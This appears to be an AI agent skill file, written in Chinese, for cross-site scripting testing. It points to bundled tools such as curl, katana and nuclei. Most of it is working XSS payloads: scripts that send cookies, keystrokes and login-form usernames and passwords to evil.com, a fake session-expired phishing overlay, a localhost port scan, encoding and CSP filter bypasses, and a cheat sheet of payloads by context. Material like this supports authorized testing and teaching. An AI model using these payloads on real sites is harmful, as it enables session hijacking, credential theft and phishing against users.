---
name: XSS
title: XSS跨站脚本
description: XSS 跨站脚本测试流程，覆盖反射型、存储型、DOM 型识别，Payload 构造、过滤绕过、自动化扫描、盲 XSS 与影响验证。Use when assessing XSS vulnerabilities in authorized applications or lab targets.
---

# ⚡ XSS跨站脚本攻击 (Cross-Site Scripting Exploitation)

## 概述
XSS漏洞允许攻击者在受害者的浏览器中执行恶意脚本，窃取会话、重定向用户、篡改页面内容。


## 内置工具路径

工具目录：`userData/mopmonk_tools/`
- Windows：`subfinder.exe`、`httpx.exe`、`katana.exe`、`ffuf.exe`、`nuclei.exe`、`curl.exe`
- sqlmap：用捆绑 Python 执行 `userData/mopmonk_python/sqlmap/sqlmap.py`
- 先确认当前应用 userData，再拼接上述相对路径，不要写死盘符

## 核心技能

### 1. XSS类型识别

```bash
# 反射型XSS - 一次性执行
userData/mopmonk_tools/curl.exe -s "https://example.com/search?q=<script>alert(document.cookie)</script>"

# 存储型XSS - 持久化保存在服务器
userData/mopmonk_tools/curl.exe -s -X POST https://example.com/comment \
  -d "content=<script>alert(1)</script>&submit=Post"

# DOM型XSS - 客户端JavaScript执行
# 查看页面JS中是否使用innerHTML/document.write
userData/mopmonk_tools/curl.exe -s https://example.com | grep -E "innerHTML|outerHTML|document\.write\("
```

### 2. XSS Payload大全

```javascript
// 基础弹窗
<script>alert('XSS')</script>
<img src=x onerror=alert(1)>
<svg onload=alert(1)>
<body onload=alert(1)>
<input autofocus onfocus=alert(1)>
<details open ontoggle=alert(1)>

// 窃取Cookie
<script>fetch('https://evil.com/steal?c='+document.cookie)</script>
<img src=x onerror="this.src='https://evil.com/steal?c='+document.cookie">
<script>new Image().src='https://evil.com/steal?c='+document.cookie</script>

// 键盘记录
<script>
document.onkeypress = function(e) {
  fetch('https://evil.com/key?k='+e.key);
}
</script>

// 页面内容篡改
<script>document.body.innerHTML='<h1>Hacked</h1>'</script>

// 表单劫持
<script>
document.getElementById('login').addEventListener('submit', function(e) {
  e.preventDefault();
  fetch('https://evil.com/steal?u='+document.getElementById('user').value+'&p='+document.getElementById('pass').value);
});
</script>

// 端口扫描
<script>
for (let i=80; i<=443; i++) {
  let img = new Image();
  img.onerror = () => console.log('Port ' + i + ' open');
  img.src = 'http://localhost:' + i + '/test';
}
</script>

// 钓鱼
<script>
document.write('<div style="position:fixed;top:0;left:0;width:100%;height:100%;background:white;z-index:9999">');
document.write('<h1>Session Expired</h1><form method="POST" action="#"><input name="user" placeholder="Username"><input name="pass" type="password" placeholder="Password"><input type="submit"></form></div>');
</script>
```

### 3. XSS绕过技术

```javascript
// HTML实体编码绕过
&#60;script&#62;alert(1)&#60;/script&#62;
&lt;script&gt;alert(1)&lt;/script&gt;

// Unicode编码
\u003cscript\u003ealert(1)\u003c/script\u003e

// Base64编码
<img src=x onerror="eval(atob('YWxlcnQoMSk='))">

// JS编码
<img src=x onerror="\x61\x6c\x65\x72\x74(1)">

// 空格/换行绕过
<svg/onload=alert(1)>
<svg
onload=alert(1)>

// 大小写混合
<ScRiPt>alert(1)</ScRiPt>
<IMG SRC=x ONERROR=alert(1)>

// 双写绕过
<scr<script>ipt>alert(1)</scr</script>ipt>

// 标签嵌套
<svg><script>alert(1)</script>

// 无括号调用
<script>alert.call`1`</script>
<script>setTimeout`alert\x281\x29`</script>

// CSP绕过（有CSP时）
// 如果CSP允许google-analytics.com
<script src="https://www.google-analytics.com/analytics.js"></script>
// 使用JSONP回调
<script src="https://www.google.com/recaptcha/api.js?onload=alert(1)"></script>
```

### 4. XSS自动化扫描

```bash
# XSS 初检与入口收集
userData/mopmonk_tools/katana.exe -u https://example.com -o urls.txt
userData/mopmonk_tools/nuclei.exe -l urls.txt -tags xss
userData/mopmonk_tools/curl.exe -s "https://example.com/search?q=<script>alert(1)</script>"
```

### 5. 浏览器确认

```bash
# 用浏览器 MCP 打开带 payload 的页面，确认弹窗/回显，不使用 BeEF
```


## XSS检测速查表

| 上下文 | Payload示例 |
|:---|:---|
| HTML标签内 | `<script>alert(1)</script>` |
| HTML属性内 | `"><script>alert(1)</script>` |
| JavaScript字符串内 | `'-alert(1)-'` |
| JavaScript代码块 | `';alert(1)//` |
| CSS内 | `</style><script>alert(1)</script>` |
| URL参数 | `javascript:alert(1)` |
| Angular模板 | `{{constructor.constructor('alert(1)')()}}` |

## 常用工具

| 工具 | 用途 | 路径 |
|:---|:---|:---|
| nuclei | XSS 模板初检 | `userData/mopmonk_tools/nuclei.exe` |
| katana | 收集带参 URL | `userData/mopmonk_tools/katana.exe` |
| curl | 手工 Payload 验证 | `userData/mopmonk_tools/curl.exe` |
| 浏览器 MCP | 确认页面回显 | 已接入 |


## 参考资源
- [OWASP XSS Prevention Cheat Sheet](https://cheatsheetseries.owasp.org/cheatsheets/Cross_Site_Scripting_Prevention_Cheat_Sheet.html)
- [PayloadsAllTheThings - XSS](https://github.com/swisskyrepo/PayloadsAllTheThings/tree/master/XSS%20Injection)
- [PortSwigger XSS](https://portswigger.net/web-security/cross-site-scripting)
- [CSP Evaluator](https://csp-evaluator.withgoogle.com/)